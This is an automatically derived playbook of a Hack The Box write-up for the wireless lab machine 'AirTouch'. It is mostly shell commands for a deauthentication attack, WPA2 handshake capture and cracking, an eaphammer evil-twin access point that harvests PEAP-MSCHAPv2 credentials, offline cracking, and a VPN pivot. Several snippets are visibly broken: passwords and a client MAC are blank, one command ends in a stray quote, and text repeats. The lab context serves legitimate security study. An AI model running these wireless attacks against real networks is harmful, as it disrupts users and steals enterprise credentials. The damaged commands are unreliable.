# AirTouch

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BF06BB825CBCBB47`
> Repository: momenbasel/htb-writeups
> Original path: machines/hard/AirTouch/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/AirTouch/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Hack The Box
**Difficulty:** hard

## Description

AirTouch is a rare wireless-focused HTB machine. The attack requires capturing an 802.11 WPA2-PSK 4-way handshake, cracking it with hashcat -m 22000, then standing up an Evil Twin access point (via eaphammer) to harvest PEAP-MSCHAPv2 credentials from a connecting client. The cracked enterprise creds grant access to a VPN, from which the internal subnet is reached. Standard Linux privesc finishes the chain.

## Concept

AirTouch is a rare wireless-focused HTB machine. The attack requires capturing an 802.11 WPA2-PSK 4-way handshake, cracking it with hashcat -m 22000, then standing up an Evil Twin access point (via eaphammer) to harvest PEAP-MSCHAPv2 credentials from a connecting client. The cracked enterprise creds grant access to a VPN, from which the internal subnet is reached. Standard Linux privesc finishes the chain.

## Objective

Reproduce the documented solution for AirTouch and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 6/7 snippets parsed; none executed.

## Indicators

- 802.11 monitor mode (airmon-ng start, iw dev)
- WPA2 4-way handshake capture (airodump-ng, tcpdump, hcxdumptool)
- Deauthentication attack (aireplay-ng -0, mdk4 d)
- Handshake -> .hccapx / .22000 for hashcat
- hashcat -m 22000 (modern WPA2 mode replacing -m 2500)
- Evil-twin AP setup with eaphammer / hostapd-wpe
- PEAP-MSCHAPv2 credential harvesting + crack with asleap / hashcat -m 5500
- IPSec/OpenVPN client config recovery and pivot

## Tools

tcpdump, hashcat, docker

## Phases

### analysis: 1. Wireless Interface in Monitor Mode

Perform the documented 1. Wireless Interface in Monitor Mode step.

```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0
# -> wlan0mon
iwconfig wlan0mon
```

### analysis: 2. Capture WPA2 Handshake

Convert and crack:

```bash
sudo airodump-ng wlan0mon
# Note BSSID and CH of target SSID, e.g. AIRTOUCH_HOME on ch 6
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon &
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c  wlan0mon
# Wait for "WPA handshake: AA:BB:CC:DD:EE:FF" in airodump
```

### analysis: 2. Capture WPA2 Handshake (command 2)

Convert and crack:

```bash
hcxpcapngtool -o cap.22000 cap-01.cap
hashcat -m 22000 cap.22000 /usr/share/wordlists/rockyou.txt
# AIRTOUCH_HOME :
```

### analysis: 3. Associate to Network

Perform the documented 3. Associate to Network step.

```bash
sudo wpa_passphrase AIRTOUCH_HOME '' > wpa.conf
sudo wpa_supplicant -B -i wlan0 -c wpa.conf
sudo dhclient wlan0
```

### analysis: 4. Evil Twin + PEAP-MSCHAPv2 Harvest

Discover a corp enterprise SSID (AIRTOUCH_CORP) using PEAP-MSCHAPv2. Set up rogue AP: When a client roams to the rogue AP, you get: Crack offline:

```bash
./eaphammer --auth peap --essid AIRTOUCH_CORP \
            --interface wlan1 -i wlan0 --creds
```

### analysis: 4. Evil Twin + PEAP-MSCHAPv2 Harvest (command 2)

Discover a corp enterprise SSID (AIRTOUCH_CORP) using PEAP-MSCHAPv2. Set up rogue AP: When a client roams to the rogue AP, you get: Crack offline:

Documented artifact:
user@airtouch.htb  challenge:   response:

### analysis: 4. Evil Twin + PEAP-MSCHAPv2 Harvest (command 3)

Discover a corp enterprise SSID (AIRTOUCH_CORP) using PEAP-MSCHAPv2. Set up rogue AP: When a client roams to the rogue AP, you get: Crack offline:

```bash
hashcat -m 5500 ntlm.txt /usr/share/wordlists/rockyou.txt
# user@airtouch.htb :
```

### lateral_movement: 5. VPN Pivot

Perform the documented 5. VPN Pivot step.

```bash
sudo openvpn --config airtouch.ovpn --auth-user-pass ")
# Internal subnet now reachable (10.x.y.0/24)
```

## Lessons Learned

- HTB wireless boxes assume you have a compatible USB wifi adapter (Alfa AWUS036ACH or similar) in monitor + injection mode.
- Always prefer hashcat -m 22000 over the legacy -m 2500 for WPA2 in 2026.
- eaphammer (or hostapd-wpe + freeradius-wpe) is the canonical PEAP-MSCHAPv2 harvest stack.
- PEAP-MSCHAPv2 is *still* deployed in 2026 despite being weakened to a single DES brute-force by asleap since 2012.
- The "wireless" portion of HTB challenges typically converts to classical pivoting the moment you obtain VPN credentials - same Linux priv-esc playbook applies.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/hard/AirTouch/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/AirTouch/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
